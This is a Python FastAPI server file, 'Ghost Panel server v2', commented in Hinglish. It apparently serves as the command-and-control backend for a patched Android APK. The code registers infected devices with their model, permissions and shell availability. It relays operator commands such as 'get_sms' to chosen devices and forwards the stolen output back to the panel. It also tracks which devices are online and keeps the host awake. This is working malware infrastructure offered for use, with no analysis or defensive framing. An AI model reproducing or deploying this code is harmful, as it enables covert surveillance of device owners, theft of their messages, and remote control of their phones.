"""
Ghost Panel server  v2
Protocol 100% matched to the patched APK (WebSocketClient.java).

Client -> server (APK side):
  {"type":"client_connected","id":...,"info":{model,android,brand},"permissions":{...},"shell":bool}
  {"type":"permissions","clientId":...,"permissions":{...}}
  {"type":"response","clientId":...,"command":...,"output":"..."}
  {"type":"response","clientId":...,"command":...,"chunk":N,"total":N,"done":bool,"output":"[..]"}
  {"type":"pong"}

Server -> client:
  {"type":"server_ping"}      (APK replies pong)
  {"type":"command","command":"get_sms","limit":100}

Server -> panel:
  {"type":"snapshot","clients":[...]}     every SNAPSHOT_INTERVAL sec  <- online state ka source of truth
  {"type":"client_connected"|"client_disconnected", ...}
  {"type":"response", ...}                forwarded as-is
  {"type":"server_status",...}
"""

from __future__ import annotations

import asyncio
import json
import os
import time
from typing import Dict, List, Optional

from fastapi import FastAPI, WebSocket, WebSocketDisconnect
from fastapi.responses import FileResponse, JSONResponse

# ---------------- tuning (env override = test friendly) ----------------
PING_INTERVAL = float(os.environ.get("PING_INTERVAL", "25"))   # silence before app-level ping
PING_MAX_MISSED = int(os.environ.get("PING_MAX_MISSED", "2"))  # unanswered pings -> drop socket
CLIENT_TTL = float(os.environ.get("CLIENT_TTL", "50"))         # GHOST FIX: itna silence = lease dead = offline
SNAPSHOT_INTERVAL = float(os.environ.get("SNAPSHOT_INTERVAL", "20"))
PANEL_TOKEN = os.environ.get("PANEL_TOKEN", "").strip()
MAX_ITEMS_PER_MSG = 2_000_000  # refuse absurd payloads

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DASHBOARD = os.path.join(BASE_DIR, "index.html")
STARTED_AT = time.time()

app = FastAPI(title="Ghost Panel")

clients: Dict[str, "Client"] = {}
admins: List["Admin"] = []


# ---------------- models ----------------
class Client:
    def __init__(self, cid: str, ws: WebSocket):
        self.id = cid
        self.ws = ws
        self.info: dict = {}
        self.permissions: dict = {}
        self.connected_at = time.time()
        self.last_seen = time.time()
        self.missed = 0
        self.lock = asyncio.Lock()

    async def send(self, payload: dict) -> bool:
        try:
            async with self.lock:
                await self.ws.send_text(json.dumps(payload, ensure_ascii=False))
            return True
        except Exception:
            return False

    def public(self) -> dict:
        return {
            "id": self.id,
            "info": self.info,
            "permissions": self.permissions,
            "connected_at": self.connected_at,
            "last_seen": self.last_seen,
            "uptime_s": round(time.time() - self.connected_at, 1),
        }


class Admin:
    def __init__(self, ws: WebSocket):
        self.ws = ws
        self.lock = asyncio.Lock()

    async def send(self, payload: dict) -> bool:
        try:
            async with self.lock:
                await self.ws.send_text(json.dumps(payload, ensure_ascii=False))
            return True
        except Exception:
            return False


def snapshot_payload() -> dict:
    return {
        "type": "snapshot",
        "ts": time.time(),
        "server_uptime_s": round(time.time() - STARTED_AT, 1),
        "count": len(clients),
        "clients": [c.public() for c in clients.values()],
    }


async def broadcast_admins(payload: dict, skip: Optional[Admin] = None) -> None:
    dead = []
    for a in list(admins):
        if a is skip:
            continue
        if not await a.send(payload):
            dead.append(a)
    for a in dead:
        if a in admins:
            admins.remove(a)


# ---------------- background snapshot loop ----------------
async def _snapshot_loop() -> None:
    while True:
        await asyncio.sleep(SNAPSHOT_INTERVAL)
        if admins:
            await broadcast_admins(snapshot_payload())


# ---------------- GHOST FIX: lease reaper ----------------
# APK har 15 sec {"type":"hb"} bhejta hai. Koi bhi wajah se device chup ho jaye
# (uninstall, force-kill, network gayab) to CLIENT_TTL ke baad card turant offline.
async def _reaper_loop() -> None:
    while True:
        await asyncio.sleep(10)
        now = time.time()
        expired = [cid for cid, c in list(clients.items())
                   if now - c.last_seen > CLIENT_TTL]
        for cid in expired:
            c = clients.pop(cid, None)
            if c is None:
                continue
            print(f"[!] client {cid} lease expired ({int(now - c.last_seen)}s silent)")
            try:
                await c.ws.close(code=4003)
            except Exception:
                pass
            await broadcast_admins({"type": "client_disconnected", "id": cid})
        if expired and admins:
            await broadcast_admins(snapshot_payload())


@app.on_event("startup")
async def _startup() -> None:
    asyncio.create_task(_snapshot_loop())
    asyncio.create_task(_reaper_loop())


# ---------------- http ----------------
@app.get("/")
async def index():
    return FileResponse(DASHBOARD, headers={"Cache-Control": "no-store"})


@app.get("/health")
async def health():
    """Uptime pinger (cron-job.org / UptimeRobot) isi ko hit kare -> Render sleep nahi karega."""
    now = time.time()
    return JSONResponse({
        "ok": True,
        "clients": len(clients),
        "admins": len(admins),
        "uptime_s": round(now - STARTED_AT, 1),
        "now": int(now),
        "client_ids": list(clients.keys()),
        "last_seen": {cid: int(c.last_seen) for cid, c in clients.items()},
    })


# ---------------- android side ----------------
@app.websocket("/client-ws")
async def client_ws(ws: WebSocket):
    await ws.accept()
    try:
        first = await asyncio.wait_for(ws.receive_text(), timeout=15)
        msg = json.loads(first)
    except Exception:
        try:
            await ws.close(code=4001)
        except Exception:
            pass
        return

    if msg.get("type") != "client_connected" or not msg.get("id"):
        # handshake nahi hua -> clients[None] wala bug yahi se aata tha
        try:
            await ws.close(code=4001)
        except Exception:
            pass
        return

    cid = str(msg["id"])
    c = Client(cid, ws)
    c.info = msg.get("info") or {}
    c.permissions = msg.get("permissions") or {}
    if "shell" in msg and "shell" not in c.permissions:
        c.permissions["shell"] = bool(msg.get("shell"))

    old = clients.get(cid)
    clients[cid] = c
    if old is not None and old.ws is not ws:
        # same device id ka purana socket band karo (duplicate cards se bachne ke liye)
        try:
            await old.ws.close(code=4002)
        except Exception:
            pass

    await broadcast_admins({"type": "client_connected", **c.public()})
    print(f"[+] client online: {cid} ({len(clients)} total)")

    try:
        while True:
            try:
                raw = await asyncio.wait_for(ws.receive_text(), timeout=PING_INTERVAL)
            except asyncio.TimeoutError:
                c.missed += 1
                if c.missed > PING_MAX_MISSED:
                    # do ping ka jawab nahi -> socket half-dead, hata do
                    print(f"[!] client {cid} unresponsive, dropping")
                    break
                if not await c.send({"type": "server_ping"}):
                    break
                continue

            c.missed = 0
            c.last_seen = time.time()

            try:
                m = json.loads(raw)
            except Exception:
                print(f"[!] bad json from {cid}: {raw[:120]}")
                continue

            t = m.get("type")
            if t == "pong":
                continue
            if t == "hb":
                # lease renew ho gaya (last_seen upar update hua) — panel ko bhejne ki zarurat nahi
                continue
            if t == "permissions":
                c.permissions = m.get("permissions") or c.permissions
                if "shell" in m:
                    c.permissions["shell"] = bool(m["shell"])
                await broadcast_admins({"type": "permissions", **c.public()})
                continue

            m["clientId"] = cid
            if not m.get("type"):
                m["type"] = "response"
            await broadcast_admins(m)

    except WebSocketDisconnect:
        pass
    except Exception as e:
        print(f"[!] client {cid} error: {e}")
    finally:
        if clients.get(cid) is c:
            clients.pop(cid, None)
            await broadcast_admins({"type": "client_disconnected", "id": cid})
            print(f"[-] client offline: {cid} ({len(clients)} total)")
            if admins:
                await broadcast_admins(snapshot_payload())


# ---------------- panel side ----------------
@app.websocket("/admin-ws")
async def admin_ws(ws: WebSocket):
    await ws.accept()
    token = ws.query_params.get("token", "")
    if PANEL_TOKEN and token != PANEL_TOKEN:
        await ws.send_text(json.dumps({"type": "auth_required", "message": "bad or missing token"}))
        try:
            await ws.close(code=4003)
        except Exception:
            pass
        return

    a = Admin(ws)
    admins.append(a)
    await a.send(snapshot_payload())
    await a.send({"type": "server_status", "uptime_s": round(time.time() - STARTED_AT, 1)})

    try:
        while True:
            raw = await ws.receive_text()
            try:
                msg = json.loads(raw)
            except Exception:
                await a.send({"type": "error", "message": "bad json"})
                continue

            t = msg.get("type")
            if t == "admin_ping":
                await a.send({"type": "admin_pong", "ts": time.time()})
                continue
            if t == "resync":
                await a.send(snapshot_payload())
                continue

            target = msg.get("targetId")
            if not target:
                continue

            c = clients.get(str(target))
            if c is None:
                await a.send({"type": "error", "targetId": target, "message": "device offline"})
                continue

            fwd = {k: v for k, v in msg.items() if k != "targetId"}
            fwd.setdefault("type", "command")
            if not await c.send(fwd):
                if clients.get(str(target)) is c:
                    clients.pop(str(target), None)
                    await broadcast_admins({"type": "client_disconnected", "id": str(target)})
                await a.send({"type": "error", "targetId": target, "message": "send failed — device dropped"})

    except WebSocketDisconnect:
        pass
    except Exception as e:
        print(f"[!] admin error: {e}")
    finally:
        if a in admins:
            admins.remove(a)


if __name__ == "__main__":
    import uvicorn

    port = int(os.environ.get("PORT", "8000"))
    uvicorn.run(app, host="0.0.0.0", port=port)
